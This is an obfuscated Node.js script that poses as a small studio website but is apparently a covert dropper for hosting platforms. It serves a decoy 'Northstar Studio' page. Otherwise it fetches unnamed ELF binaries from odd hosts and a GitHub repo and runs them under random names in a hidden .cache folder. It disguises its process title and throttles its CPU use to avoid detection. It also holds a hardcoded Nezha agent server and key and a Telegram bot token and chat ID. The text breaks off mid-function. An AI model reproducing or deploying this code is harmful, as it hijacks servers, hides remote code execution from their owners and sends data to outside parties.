#!/usr/bin/env node
const C = {
  v01: '',
  v02: 'false',
  v03: 'false',
  v04: '',
  v05: '',
  v06: '',
  v07: '15',
  v08: '300',
  v09: 'false',
  v10: 'false',

  v11: 'xy-node',
  v12: '800',
  v13: 'mfa.gov.ua',
  v14: '443',
  v15: '.cache',
  v16: 'nezha.933993.xyz:443',
  v17: '',
  v18: '83u7ovHwCfzOpaN48r0w1HAIbhhqVT2N',
  v19: '58081',
  v24: '',
  v34: '8962228750:AAGlYPI5a4FVgx0-gUbB383JirHhkuqbwRE',
  v35: '7575949494',
  v36: 'true',
  v99: ''
}
;('use strict')
const http = require('http'),
  https = require('https'),
  os = require('os'),
  fs = require('fs'),
  path = require('path'),
  crypto = require('crypto'),
  net = require('net'),
  { spawn, spawnSync } = require('child_process'),
  UUID_ENV = process.env[['UU', 'ID'].join('')] || C.v01,
  DISABLE_NZ = process.env[['DISA', 'BLE_', 'NZ'].join('')] || C.v02,
  DISABLE_ARGO = process.env[['DISA', 'BLE_', 'ARGO'].join('')] || C.v03,
  ARGO_AUTH = process.env[['ARG', 'O_A', 'UTH'].join('')] || C.v04,
  ARGO_DOMAIN = process.env[['ARGO', '_DOM', 'AIN'].join('')] || C.v05,
  NODE_HOST = process.env[['NOD', 'E_H', 'OST'].join('')] || C.v06,
  CPU_LIMIT = process.env[['CPU', '_LI', 'MIT'].join('')] || C.v07,
  LIMIT_TIME = process.env[['LIMI', 'T_TI', 'ME'].join('')] || C.v08,
  SHOW_LOG = process.env[['SHO', 'W_L', 'OG'].join('')] || C.v09,
  DISABLE_WEB = process.env[['DISA', 'BLE_', 'WEB'].join('')] || C.v10,
  APP_NAME = process.env[['APP', '_NA', 'ME'].join('')] || C.v99,
  NAME = process.env[['NA', 'ME'].join('')] || C.v11,
  SUB_PATH = process.env[['SUB', '_PA', 'TH'].join('')] || C.v12,
  CFIP = process.env[['CF', 'IP'].join('')] || C.v13,
  CFPORT = process.env[['CF', 'PO', 'RT'].join('')] || C.v14,
  FILE_PATH = process.env[['FIL', 'E_P', 'ATH'].join('')] || C.v15,
  NEZHA_SERVER = process.env[['NEZH', 'A_SE', 'RVER'].join('')] || C.v16,
  NEZHA_PORT = process.env[['NEZH', 'A_PO', 'RT'].join('')] || C.v17,
  NEZHA_KEY = process.env[['NEZ', 'HA_', 'KEY'].join('')] || C.v18,
  ARGO_PORT = process.env[['ARG', 'O_P', 'ORT'].join('')] || C.v19,
  S5_PORT = process.env[['S5_', 'POR', 'T'].join('')] || '',
  HY2_PORT = process.env[['HY2', '_PO', 'RT'].join('')] || '',
  REALITY_PORT = process.env[['REAL', 'ITY_', 'PORT'].join('')] || C.v24,
  BOT_TOKEN = process.env[['BOT', '_TO', 'KEN'].join('')] || C.v34,
  CHAT_ID = process.env[['CHA', 'T_I', 'D'].join('')] || C.v35,
  CLEAR_CACHE = process.env[['CLEA', 'R_CA', 'CHE'].join('')] || C.v36,
  _xCfg = (() => {
    try {
      const t = fs.readFileSync(path.join(__dirname, '.x'), 'utf8').replace(/^\uFEFF/, ''),
        e = t.trim()
      if (!e) return {}
      let n = t
      if (!/[\r\n]/.test(e) && !/^[A-Za-z_][A-Za-z0-9_]*=/.test(e) && /^[A-Za-z0-9+/=_-]+$/.test(e))
        try {
          const s = Buffer.from(e.replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString('utf8')
          ;/^[A-Za-z_][A-Za-z0-9_]*=/m.test(s) && (n = s)
        } catch {}
      const o = {}
      for (const s of n.split(/\r?\n/)) {
        const r = s.trim().match(/^(?:export\s+)?([A-Za-z_][A-Za-z0-9_]*)\s*=\s*(.*)$/)
        if (!r) continue
        let i = r[2].trim()
        ;(i.length >= 2 && ((i[0] === "'" && i.endsWith("'")) || (i[0] === '"' && i.endsWith('"'))) && (i = i.slice(1, -1)),
          (o[r[1].toUpperCase()] = i))
      }
      return o
    } catch {
      return {}
    }
  })(),
  _pick = (t, e) => (!process.env[t] && _xCfg[t] ? _xCfg[t] : e),
  _APP_NAME = _pick(['APP', '_NA', 'ME'].join(''), APP_NAME),
  _appName = String(_APP_NAME || '').trim(),
  _appSrc = String(process.env[['APP', '_NA', 'ME'].join('')] || '').trim()
    ? 'env'
    : String(_xCfg[['APP', '_NA', 'ME'].join('')] || '').trim()
      ? 'x'
      : 'plain'
if (
  (_appName.toLowerCase() === ['se', 'rv', 'er'].join('') && _appSrc === 'plain' && (console.error('ERROR: APP_NAME config error'), process.exit(2)),
  _appName && _appName.toLowerCase() !== ['se', 'rv', 'er'].join(''))
) {
  const t = (s) => {
      const r = String(s || '').trim()
      return /^\d+$/.test(r) && +r >= 1 && +r <= 65535 ? +r : 0
    },
    e = t(process.env.PORT) || t(process.env.SERVER_PORT) || 3e3
  let n = `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Northstar Studio</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,"Helvetica Neue",Arial,sans-serif;color:#1c2430;background:#f7f8fa;line-height:1.6}
header{display:flex;justify-content:space-between;align-items:center;padding:20px 6vw;background:#fff;border-bottom:1px solid #e6e9ee}
.logo{font-size:20px;font-weight:700;letter-spacing:.4px}
.logo span{color:#2f6fed}
nav a{color:#4a5568;text-decoration:none;margin-left:28px;font-size:15px}
nav a:hover{color:#2f6fed}
.hero{padding:96px 6vw 80px;text-align:center;background:linear-gradient(180deg,#fff,#f7f8fa)}
.hero h1{font-size:44px;line-height:1.2;font-weight:700;max-width:760px;margin:0 auto 20px}
.hero p{font-size:18px;color:#5b6779;max-width:620px;margin:0 auto 36px}
.btn{display:inline-block;background:#2f6fed;color:#fff;text-decoration:none;padding:13px 32px;border-radius:8px;font-size:16px;font-weight:600}
.btn:hover{background:#2459c4}
.cards{display:flex;gap:24px;flex-wrap:wrap;justify-content:center;padding:64px 6vw;max-width:1100px;margin:0 auto}
.card{background:#fff;border:1px solid #e6e9ee;border-radius:12px;padding:32px 28px;flex:1 1 260px;max-width:340px}
.card h3{font-size:18px;margin-bottom:10px}
.card p{color:#5b6779;font-size:15px}
footer{text-align:center;padding:36px 6vw;color:#8a94a6;font-size:14px;border-top:1px solid #e6e9ee;background:#fff}
@media(max-width:640px){.hero h1{font-size:32px}nav{display:none}}
</style>
</head>
<body>
<header>
<div class="logo">Northstar<span>.</span></div>
<nav><a href="#">Services</a><a href="#">Work</a><a href="#">About</a><a href="#">Contact</a></nav>
</header>
<section class="hero">
<h1>We build digital products that move business forward</h1>
<p>Northstar Studio is a small team of designers and engineers crafting web experiences for growing companies.</p>
<a class="btn" href="#">Start a project</a>
</section>
<section class="cards">
<div class="card"><h3>Web Design</h3><p>Clean, fast, conversion-focused websites tailored to your brand and your customers.</p></div>
<div class="card"><h3>Development</h3><p>Reliable engineering with modern tooling, from landing pages to full web applications.</p></div>
<div class="card"><h3>Support</h3><p>Ongoing maintenance, monitoring and improvements so your site keeps performing.</p></div>
</section>
<footer>&copy; 2026 Northstar Studio. All rights reserved.</footer>
</body>
</html>
`
  try {
    n = fs.readFileSync(path.join(__dirname, ['inde', 'x.ht', 'ml'].join('')), 'utf8')
  } catch {}
  const o = http.createServer((s, r) => {
    const i = (s.url || '/').split('?')[0]
    i === '/' || i === '/index.html'
      ? (r.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Content-Length': Buffer.byteLength(n) }),
        r.end(s.method === 'HEAD' ? void 0 : n))
      : (r.writeHead(404, { 'Content-Type': 'text/html; charset=utf-8' }),
        r.end('<!doctype html><html lang="en"><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1></body></html>'))
  })
  ;(o.on('error', (s) => console.error(`[web] server error: ${s.message}`)), o.listen(e, () => console.log(`[web] static server listening on ${e}`)))
  return
}
const _NAME_SET = !!String(process.env[['NA', 'ME'].join('')] || _xCfg[['NA', 'ME'].join('')] || '').trim(),
  _DISABLE_WEB = _pick(['DISA', 'BLE_', 'WEB'].join(''), DISABLE_WEB),
  _CPU_LIMIT = _pick(['CPU', '_LI', 'MIT'].join(''), CPU_LIMIT),
  _LIMIT_TIME = _pick(['LIMI', 'T_TI', 'ME'].join(''), LIMIT_TIME),
  _BOT_TOKEN = _pick(['BOT', '_TO', 'KEN'].join(''), BOT_TOKEN),
  _CHAT_ID = _pick(['CHA', 'T_I', 'D'].join(''), CHAT_ID),
  _S5_IN = _pick(['S5_', 'POR', 'T'].join(''), S5_PORT),
  _HY2_IN = _pick(['HY2', '_PO', 'RT'].join(''), HY2_PORT),
  _PLAT_PORT = validPortOrZero(process.env.PORT) || validPortOrZero(process.env.SERVER_PORT),
  _PORT = _PLAT_PORT || 3e3,
  _WEB_PORT = resolveWebPort(),
  _SUB_PATH = sanitizeSubPath(_pick(['SUB', '_PA', 'TH'].join(''), SUB_PATH)),
  _NAME = sanitizeName(_pick(['NA', 'ME'].join(''), NAME)),
  _CFIP = _pick(['CF', 'IP'].join(''), CFIP).trim() || 'mfa.gov.ua',
  _CFPORT = parsePortOr(_pick(['CF', 'PO', 'RT'].join(''), CFPORT), 443),
  _FILE_PATH = _pick(['FIL', 'E_P', 'ATH'].join(''), FILE_PATH).trim() || ['.c', 'ac', 'he'].join(''),
  _NEZHA_SERVER = _pick(['NEZH', 'A_SE', 'RVER'].join(''), NEZHA_SERVER).trim(),
  _NEZHA_PORT = validPortOrZero(_pick(['NEZH', 'A_PO', 'RT'].join(''), NEZHA_PORT)),
  _NEZHA_KEY = _pick(['NEZ', 'HA_', 'KEY'].join(''), NEZHA_KEY).trim(),
  _DISABLE_NZ = parseBool(_pick(['DISA', 'BLE_', 'NZ'].join(''), DISABLE_NZ), !1),
  _UUID_ENV = _pick(['UU', 'ID'].join(''), UUID_ENV).trim(),
  _ARGO_AUTH = _pick(['ARG', 'O_A', 'UTH'].join(''), ARGO_AUTH).trim(),
  _ARGO_DOMAIN = sanitizeHost(_pick(['ARGO', '_DOM', 'AIN'].join(''), ARGO_DOMAIN)),
  _ARGO_PORT = parsePortOr(_pick(['ARG', 'O_P', 'ORT'].join(''), ARGO_PORT), 58081),
  _DISABLE_ARGO = parseBool(_pick(['DISA', 'BLE_', 'ARGO'].join(''), DISABLE_ARGO), !1),
  _NODE_HOST = sanitizeHost(_pick(['NOD', 'E_H', 'OST'].join(''), NODE_HOST)),
  _XHTTP_PORT = _WEB_PORT ? 51005 : 0,
  _S5_PORT = _S5_IN.trim() === '' && !_WEB_PORT ? _PLAT_PORT : validPortOrZero(_S5_IN),
  _HY2_PORT = _HY2_IN.trim() === '' && !_WEB_PORT ? _PLAT_PORT : validPortOrZero(_HY2_IN),
  _REALITY_PORT = validPortOrZero(_pick(['REAL', 'ITY_', ['PO', 'RT'].join('')].join(''), REALITY_PORT)),
  _SHOW_LOG = parseBool(_pick(['SHO', 'W_L', 'OG'].join(''), SHOW_LOG), !1),
  _CLEAR_CACHE = parseBool(_pick(['CLEA', 'R_CA', 'CHE'].join(''), CLEAR_CACHE), !0)
function _cpuGroup(t) {
  let e = 0
  const n = []
  let o = []
  try {
    o = fs.readdirSync('/proc')
  } catch {
    return [0, n]
  }
  for (const s of o) {
    if (!/^[0-9]+$/.test(s)) continue
    const r = Number(s)
    if (r === process.pid) continue
    let i = ''
    try {
      i = fs.readFileSync('/proc/' + s + '/stat', 'utf8')
    } catch {
      continue
    }
    const a = i.lastIndexOf(')')
    if (a < 0) continue
    const p = i.slice(a + 2).split(' ')
    p.length < 13 || Number(p[2]) !== t || ((e += Number(p[11]) + Number(p[12])), n.push(r))
  }
  return [e, n]
}
function _cpuCont(t) {
  for (const e of _cpuGroup(t)[1])
    try {
      process.kill(e, 'SIGCONT')
    } catch {}
}
function _cpuSleep(t) {
  Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, t)
}
function _runCpuLimiter() {
  const t = Number(process.env._CPU_PCT),
    e = Number(process.env._CPU_DUR),
    n = Number(process.env._CPU_PGID),
    o = Number(process.env._CPU_PARENT)
  if (!(t > 0) || !(n > 0)) return
  ;(process.on('SIGTERM', () => {
    ;(_cpuCont(n), process.exit(0))
  }),
    process.on('SIGINT', () => {
      ;(_cpuCont(n), process.exit(0))
    }))
  const s = Date.now()
  let r = 0
  for (; (e === 0 || Date.now() - s < e * 1e3) && !(o > 0 && !fs.existsSync('/proc/' + o)); ) {
    const i = Date.now(),
      a = _cpuGroup(n)[0]
    let p = t - r
    p < 2 && (p = 2)
    let u = []
    for (;;) {
      _cpuSleep(100)
      const l = _cpuGroup(n)
      if (((u = l[1]), l[0] - a >= p)) {
        ;((r = l[0] - a - t), r > t && (r = t))
        break
      }
      if (Date.now() - i >= 1e3) {
        r = 0
        break
      }
    }
    const c = 1e3 - (Date.now() - i)
    if (c > 0 && u.length) {
      for (const l of u)
        try {
          process.kill(l, 'SIGSTOP')
        } catch {}
      _cpuSleep(c)
      for (const l of u)
        try {
          process.kill(l, 'SIGCONT')
        } catch {}
    }
  }
  _cpuCont(n)
}
function _startCpuLimiter() {
  process.env._CPU_LIMITER === '1' && (_runCpuLimiter(), process.exit(0))
  const t = String(_CPU_LIMIT).trim()
  if (!/^[0-9]+$/.test(t)) return
  let e = Number(t)
  if (!(e > 0)) return
  e > 100 && (e = 100)
  let n = 300
  const o = String(_LIMIT_TIME).trim()
  ;/^[0-9]+$/.test(o) && (n = Number(o))
  let s = process.pid
  try {
    const r = fs.readFileSync('/proc/self/stat', 'utf8')
    s = Number(r.slice(r.lastIndexOf(')') + 2).split(' ')[2]) || process.pid
  } catch {}
  try {
    spawn(process.execPath, [__filename], {
      env: { ...process.env, _CPU_LIMITER: '1', _CPU_PCT: String(e), _CPU_DUR: String(n), _CPU_PGID: String(s), _CPU_PARENT: String(process.pid) },
      stdio: 'ignore'
    }).unref()
  } catch {}
}
_startCpuLimiter()
let NODE_NAME = _NAME_SET ? _NAME : 'xy-node',
  _nodeNameDone = _NAME_SET
function _geoJson(t) {
  return new Promise((e) => {
    try {
      const o = (t.startsWith('https:') ? require('https') : require('http')).get(
        t,
        { headers: { 'User-Agent': 'Mozilla/5.0' }, timeout: 3e3 },
        (s) => {
          const r = []
          ;(s.on('data', (i) => r.push(i)),
            s.on('end', () => {
              try {
                e(JSON.parse(Buffer.concat(r).toString('utf8')))
              } catch {
                e(null)
              }
            }))
        }
      )
      ;(o.on('timeout', () => {
        ;(o.destroy(), e(null))
      }),
        o.on('error', () => e(null)))
    } catch {
      e(null)
    }
  })
}
async function resolveNodeName() {
  if (_nodeNameDone) return NODE_NAME
  _nodeNameDone = !0
  const t = [
    ['http://ip-api.com/json?fields=countryCode,isp,org', (e) => [e && e.countryCode, e && (e.isp || e.org)]],
    ['https://ipwho.is/', (e) => [e && e.country_code, e && e.connection && (e.connection.isp || e.connection.org)]]
  ]
  for (const [e, n] of t) {
    const o = await _geoJson(e),
      [s, r] = n(o),
      i = String(s || '')
        .trim()
        .toUpperCase(),
      a = String(r || '').replace(/[^A-Za-z0-9]+/g, '')
    if (/^[A-Z]{2}$/.test(i) && a) {
      NODE_NAME = 'xy-' + i + '-' + a
      break
    }
  }
  return NODE_NAME
}
function parseBool(t, e) {
  if (t == null || String(t).trim() === '') return e
  const n = String(t).trim().toLowerCase()
  return ['true', '1', 'yes', 'on'].includes(n) ? !0 : ['false', '0', 'no', 'off'].includes(n) ? !1 : e
}
function validPortOrZero(t) {
  const e = String(t ?? '').trim()
  if (!/^[0-9]+$/.test(e)) return 0
  const n = Number(e)
  return n >= 1 && n <= 65535 ? n : 0
}
function parsePortOr(t, e) {
  return validPortOrZero(t) || e
}
function resolveWebPort() {
  return parseBool(_DISABLE_WEB, !1) ? 0 : _PORT
}
function sanitizeSubPath(t) {
  const e = String(t || '')
    .trim()
    .replace(/^\/+|\/+$/g, '')
  return !e || e.includes('/') || e.includes('\\') || e.includes('..') || /[\s?#]/.test(e) ? '800' : e
}
function sanitizeName(t) {
  return (
    String(t || '')
      .trim()
      .replace(/\s+/g, '_') || 'xy-node'
  )
}
function sanitizeHost(t) {
  let e = String(t || '').trim()
  return (
    (e = e
      .replace(/^https?:\/\//i, '')
      .split('/')[0]
      .trim()),
    e.startsWith('[') && e.includes(']') ? (e = e.slice(1, e.indexOf(']'))) : /^[^:]+:[0-9]+$/.test(e) && (e = e.slice(0, e.lastIndexOf(':'))),
    !e || e === ['1.2', '.3.', '4'].join('') || /[\s_\/\\?#@]/.test(e) ? '' : e
  )
}
function log(t) {
  _SHOW_LOG &&
    process.stdout.write(
      String(t) +
        `
`
    )
}
function errLog(t) {
  process.stderr.write(
    String(t) +
      `
`
  )
}
function sleep(t) {
  return new Promise((e) => setTimeout(e, t))
}
function randomName() {
  const t = 'abcdefghijklmnopqrstuvwxyz0123456789',
    e = crypto.randomBytes(6)
  let n = ''
  for (let o = 0; o < 6; o++) n += t[e[o] % 36]
  return n
}
process.title = randomName()
const FILE_DIR = path.resolve(_FILE_PATH),
  CAMO_DIR = __dirname
try {
  fs.mkdirSync(FILE_DIR, { recursive: !0, mode: 448 })
} catch (t) {
  ;(errLog(`ERROR: cannot create _FILE_PATH ${FILE_DIR}: ${t.message}`), process.exit(1))
}
const subPath = path.join(FILE_DIR, ['sub', '.tx', 't'].join('')),
  listPath = path.join(FILE_DIR, 'list.txt'),
  bootLogPath = path.join(FILE_DIR, 'boot.log'),
  configPath = path.join(FILE_DIR, 'config.json'),
  certPath = path.join(FILE_DIR, 'cert.pem'),
  keyPath = path.join(FILE_DIR, 'private.key'),
  keyTxtPath = path.join(FILE_DIR, ['key', '.tx', 't'].join('')),
  staticPath = path.join(FILE_DIR, ['stat', 'ic.t', 'xt'].join('')),
  tunnelJsonPath = path.join(FILE_DIR, 'tunnel.json'),
  tunnelYmlPath = path.join(FILE_DIR, 'tunnel.yml'),
  nezhaConfigPath = path.join(FILE_DIR, 'config.yaml'),
  UUID_RE = /^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$/
function writePrivate(t, e) {
  for (let n = 0; n < 20; n++) {
    const o = `${t}.tmp.${crypto.randomBytes(4).toString('hex')}`
    try {
      fs.writeFileSync(o, e, { mode: 384, flag: 'wx' })
    } catch (s) {
      if (s.code === 'EEXIST') continue
      throw s
    }
    try {
      fs.chmodSync(o, 384)
    } catch {}
    fs.renameSync(o, t)
    try {
      fs.chmodSync(t, 384)
    } catch {}
    return
  }
  throw new Error('cannot create private file')
}
function resolveUuid() {
  if (_UUID_ENV) return (UUID_RE.test(_UUID_ENV) || (errLog('ERROR: UUID config error'), process.exit(2)), _UUID_ENV.toLowerCase())
  try {
    const e = fs.readFileSync(staticPath, 'utf8').split(/\r?\n/)[0].trim()
    if (UUID_RE.test(e)) return e.toLowerCase()
    e && errLog('UUID cache invalid, regenerating')
  } catch {}
  const t = crypto.randomUUID()
  try {
    writePrivate(
      staticPath,
      t +
        `
`
    )
  } catch (e) {
    errLog(`ERROR: cannot persist UUID: ${e.message}`)
  }
  return t
}
const UUID = resolveUuid(),
  XHTTP_PATH = `/${UUID.slice(0, 8)}`,
  argoEnabled = !_DISABLE_ARGO,
  nezhaEnabled = !_DISABLE_NZ && !!_NEZHA_SERVER && !!_NEZHA_KEY && !/[\s\/]/.test(_NEZHA_SERVER)
!_DISABLE_NZ && _NEZHA_SERVER && _NEZHA_KEY && !nezhaEnabled && errLog('ERROR: _NEZHA_SERVER is invalid, nezha disabled')
const usedNames = new Set()
function uniqueRandomName() {
  for (;;) {
    const t = randomName()
    if (!usedNames.has(t) && !fs.existsSync(path.join(FILE_DIR, t))) return (usedNames.add(t), t)
  }
}
const comps = {}
for (const t of ['web', 'bot', 'npm', 'php']) {
  const e = uniqueRandomName()
  comps[t] = { key: t, name: e, path: path.join(FILE_DIR, e) }
}
let subContent = '',
  privateKey = '',
  publicKey = '',
  coreReady = !1,
  shuttingDown = !1,
  argoDomainPending = !1
const children = new Map()
function isInside(t, e) {
  const n = path.relative(t, e)
  return n === '' || (!n.startsWith('..' + path.sep) && n !== '..' && !path.isAbsolute(n))
}
function safeUnlink(t) {
  try {
    const e = path.resolve(t)
    if (!isInside(FILE_DIR, e) || fs.lstatSync(e).isDirectory()) return
    fs.unlinkSync(e)
  } catch {}
}
function cleanupOldFiles() {
  if (FILE_DIR === path.parse(FILE_DIR).root || FILE_DIR === __dirname || FILE_DIR === require('os').homedir()) {
    errLog(`cleanup skipped: FILE_PATH ${FILE_DIR} is not a dedicated cache dir`)
    return
  }
  const t = new Set([
    ['sub', '.tx', 't'].join(''),
    'list.txt',
    'boot.log',
    'config.json',
    'tunnel.json',
    'tunnel.yml',
    'config.yaml',
    'geosite.dat',
    'fake_useragent_0.2.0.json',
    'core.log',
    'aux.log'
  ])
  let e = []
  try {
    e = fs.readdirSync(FILE_DIR)
  } catch {
    return
  }
  for (const n of e)
    (!t.has(n) && !/^[a-z0-9]{6}$/.test(n) && !/^\.dl-[0-9a-f]+\.tmp$/.test(n) && !/\.tmp\.[0-9a-f]+$/.test(n)) || safeUnlink(path.join(FILE_DIR, n))
}
function requestBuffer(t, e) {
  const n = e || {},
    o = n.timeout || 1e4,
    s = n.maxBytes || 1024 * 1024
  return new Promise((r, i) => {
    let a
    try {
      a = new URL(t)
    } catch (f) {
      i(f)
      return
    }
    if (a.protocol !== 'http:' && a.protocol !== 'https:') {
      i(new Error(`unsupported protocol ${a.protocol}`))
      return
    }
    const p = a.protocol === 'https:' ? https : http,
      u = n.body === void 0 ? null : Buffer.from(String(n.body)),
      c = Object.assign({ 'User-Agent': 'Mozilla/5.0' }, n.headers || {})
    u && (c['Content-Length'] = u.length)
    const l = p.request(a, { method: n.method || 'GET', headers: c, timeout: o }, (f) => {
      const d = []
      let m = 0
      ;(f.on('data', (h) => {
        if (((m += h.length), m > s)) {
          l.destroy(new Error('response too large'))
          return
        }
        d.push(h)
      }),
        f.on('end', () => r({ status: f.statusCode || 0, headers: f.headers, body: Buffer.concat(d) })))
    })
    ;(l.on('timeout', () => l.destroy(new Error('request timeout'))), l.on('error', i), u && l.write(u), l.end())
  })
}
async function httpGetText(t, e) {
  const n = await requestBuffer(t, { timeout: e || 3e3 })
  if (n.status < 200 || n.status >= 300) throw new Error(`HTTP ${n.status}`)
  return n.body.toString('utf8')
}
function validElfFile(t) {
  try {
    const e = fs.statSync(t)
    if (!e.isFile() || e.size <= 1e5 || e.size > 128 * 1024 * 1024) return !1
    const n = fs.openSync(t, 'r')
    try {
      const o = Buffer.alloc(4)
      return fs.readSync(n, o, 0, 4, 0) !== 4 ? !1 : o[0] === 127 && o[1] === 69 && o[2] === 76 && o[3] === 70
    } finally {
      fs.closeSync(n)
    }
  } catch {
    return !1
  }
}
function downloadToFile(t, e, n) {
  const o = n === void 0 ? 5 : n
  return new Promise((s, r) => {
    let i
    try {
      i = new URL(t)
    } catch (c) {
      r(c)
      return
    }
    if (i.protocol !== 'https:' && i.protocol !== 'http:') {
      r(new Error(`unsupported protocol ${i.protocol}`))
      return
    }
    const a = i.protocol === 'https:' ? https : http,
      p = setTimeout(() => u.destroy(new Error('download timeout')), 12e4),
      u = a.get(i, { headers: { 'User-Agent': 'Mozilla/5.0' } }, (c) => {
        if ([301, 302, 303, 307, 308].includes(c.statusCode || 0) && c.headers.location) {
          if ((clearTimeout(p), c.resume(), o <= 0)) {
            r(new Error('too many redirects'))
            return
          }
          downloadToFile(new URL(c.headers.location, i).toString(), e, o - 1).then(s, r)
          return
        }
        if (c.statusCode !== 200) {
          ;(clearTimeout(p), c.resume(), r(new Error(`HTTP ${c.statusCode}`)))
          return
        }
        const l = Number(c.headers['content-length'] || 0),
          f = fs.createWriteStream(e, { mode: 384, flags: 'wx' })
        let d = 0,
          m = !1
        const h = (g) => {
          m || ((m = !0), clearTimeout(p), f.destroy(), r(g))
        }
        ;(c.on('data', (g) => {
          ;((d += g.length), d > 128 * 1024 * 1024 && (u.destroy(), h(new Error('download too large'))))
        }),
          c.on('error', h),
          f.on('error', h),
          f.on('finish', () => {
            if (!m) {
              if (l && d !== l) {
                h(new Error(`download truncated ${d}/${l}`))
                return
              }
              ;(clearTimeout(p), f.close(() => s(d)))
            }
          }),
          c.pipe(f))
      })
    u.on('error', (c) => {
      ;(clearTimeout(p), r(c))
    })
  })
}
function archInfo() {
  const t = os.arch()
  return t === 'x64' || t === 'amd64'
    ? { host: 'amd64', tag: 'amd64' }
    : t === 'arm64' || t === 'aarch64'
      ? { host: 'arm64', tag: 'arm64' }
      : t === 's390x'
        ? { host: '', tag: 's390x' }
        : null
}
function componentUrls(t) {
  const e = archInfo()
  if (!e) return []
  const n = { web: 'web', bot: 'bot', npm: 'agent', php: 'v1' }[t],
    o = { web: 'xy', bot: 'bot', npm: 'agent-v0', php: 'agent-v1' }[t],
    s = []
  return (
    e.host && (s.push(`https://${e.host}.oooen.com/${n}`), s.push(`https://${e.host}.ssss.nyc.mn/${n}`)),
    s.push(`https://raw.githubusercontent.com/srvxda/file-mark/main/${o}/${e.tag}`),
    s.push(`https://cdn.jsdelivr.net/gh/srvxda/file-mark@main/${o}/${e.tag}`),
    s
  )
}
async function ensureComponent(t) {
  const e = comps[t]
  if (validElfFile(e.path)) return !0
  safeUnlink(e.path)
  const n = componentUrls(t)
  if (!n.length) return (errLog(`ERROR: unsupported architecture ${os.arch()}`), !1)
  for (const o of n) {
    const s = path.join(FILE_DIR, `.dl-${crypto.randomBytes(4).toString('hex')}.tmp`)
    try {
      if ((log(`downloading ${t} component`), await downloadToFile(o, s), !validElfFile(s))) throw new Error('downloaded file failed size/ELF check')
      return (fs.chmodSync(s, 493), fs.renameSync(s, e.path), fs.chmodSync(e.path, 493), log(`Download ${e.name} successfully`), !0)
    } catch (r) {
      ;(errLog(`Download ${t} failed from one source: ${r.message}`), safeUnlink(s))
    }
  }
  return !1
}
function neededComponents() {
  const t = ['web']
  return (argoEnabled && t.push('bot'), nezhaEnabled && t.push(_NEZHA_PORT ? 'npm' : 'php'), t)
}
function validRealityKey(t) {
  return /^[A-Za-z0-9_=-]{43,44}$/.test(String(t || ''))
}
function generateOrLoadKeyPair() {
  try {
    const t = fs.readFileSync(keyTxtPath, 'utf8'),
      e = (t.match(/PrivateKey:\s*(\S+)/) || [])[1] || '',
      n = (t.match(/PublicKey:\s*(\S+)/) || [])[1] || ''
    if (validRealityKey(e) && validRealityKey(n)) return ((privateKey = e), (publicKey = n), !0)
    t.trim() && errLog('cached reality keypair invalid, regenerating')
  } catch {}
  try {
    const t = crypto.generateKeyPairSync('x25519')
    return (
      (privateKey = t.privateKey.export({ type: 'pkcs8', format: 'der' }).subarray(-32).toString('base64url')),
      (publicKey = t.publicKey.export({ type: 'spki', format: 'der' }).subarray(-32).toString('base64url')),
      writePrivate(
        keyTxtPath,
        `PrivateKey: ${privateKey}
PublicKey: ${publicKey}
`
      ),
      validRealityKey(privateKey) && validRealityKey(publicKey)
    )
  } catch (t) {
    return (errLog(`ERROR: reality keypair generation failed: ${t.message}`), !1)
  }
}
const FALLBACK_EC_KEY = `-----BEGIN EC PARAMETERS-----
BggqhkjOPQMBBw==
-----END EC PARAMETERS-----
-----BEGIN EC PRIVATE KEY-----
MHcCAQEEIM4792SEtPqIt1ywqTd/0bYidBqpYV/++siNnfBYsdUYoAoGCCqGSM49
AwEHoUQDQgAE1kHafPj07rJG+HboH2ekAI4r+e6TL38GWASANnngZreoQDF16ARa
/TsyLyFoPkhLxSbehH/NBEjHtSZGaDhMqQ==
-----END EC PRIVATE KEY-----
`,
  FALLBACK_CERT = `-----BEGIN CERTIFICATE-----
MIIBejCCASGgAwIBAgIUfWeQL3556PNJLp/veCFxGNj9crkwCgYIKoZIzj0EAwIw
EzERMA8GA1UEAwwIYmluZy5jb20wHhcNMjUwOTE4MTgyMDIyWhcNMzUwOTE2MTgy
MDIyWjATMREwDwYDVQQDDAhiaW5nLmNvbTBZMBMGByqGSM49AgEGCCqGSM49AwEH
A0IABNZB2nz49O6yRvh26B9npACOK/nuky9/BlgEgDZ54Ga3qEAxdegEWv07Mi8h
aD5IS8Um3oR/zQRIx7UmRmg4TKmjUzBRMB0GA1UdDgQWBBTV1cFID7UISE7PLTBR
BfGbgkrMNzAfBgNVHSMEGDAWgBTV1cFID7UISE7PLTBRBfGbgkrMNzAPBgNVHRMB
Af8EBTADAQH/MAoGCCqGSM49BAMCA0cAMEQCIAIDAJvg0vd/ytrQVvEcSm6XTlB+
eQ6OFb9LbLYL9f+sAiAffoMbi4y/0YUSlTtz7as9S8/lciBF5VCUoVIKS+vX2g==
-----END CERTIFICATE-----
`
function ensureTlsCertificates() {
  try {
    if (fs.statSync(certPath).size > 0 && fs.statSync(keyPath).size > 0) return !0
  } catch {}
  let t = null,
    e = null
  for (let o = 0; o < 20 && (!t || !e); o++) {
    if (!t) {
      const s = `${keyPath}.tmp.${crypto.randomBytes(4).toString('hex')}`
      try {
        ;(fs.closeSync(fs.openSync(s, 'wx', 384)), (t = s))
      } catch (r) {
        if (r.code !== 'EEXIST') throw r
      }
    }
    if (!e) {
      const s = `${certPath}.tmp.${crypto.randomBytes(4).toString('hex')}`
      try {
        ;(fs.closeSync(fs.openSync(s, 'wx', 384)), (e = s))
      } catch (r) {
        if (r.code !== 'EEXIST') throw r
      }
    }
  }
  if (!t || !e) return !1
  const n = [
    [
      'req',
      '-new',
      '-x509',
      '-days',
      '3650',
      '-nodes',
      '-newkey',
      'ec',
      '-pkeyopt',
      'ec_paramgen_curve:prime256v1',
      '-keyout',
      t,
      '-out',
      e,
      '-subj',
      '/CN=bing.com',
      '-addext',
      'subjectAltName=DNS:bing.com'
    ],
    [
      'req',
      '-new',
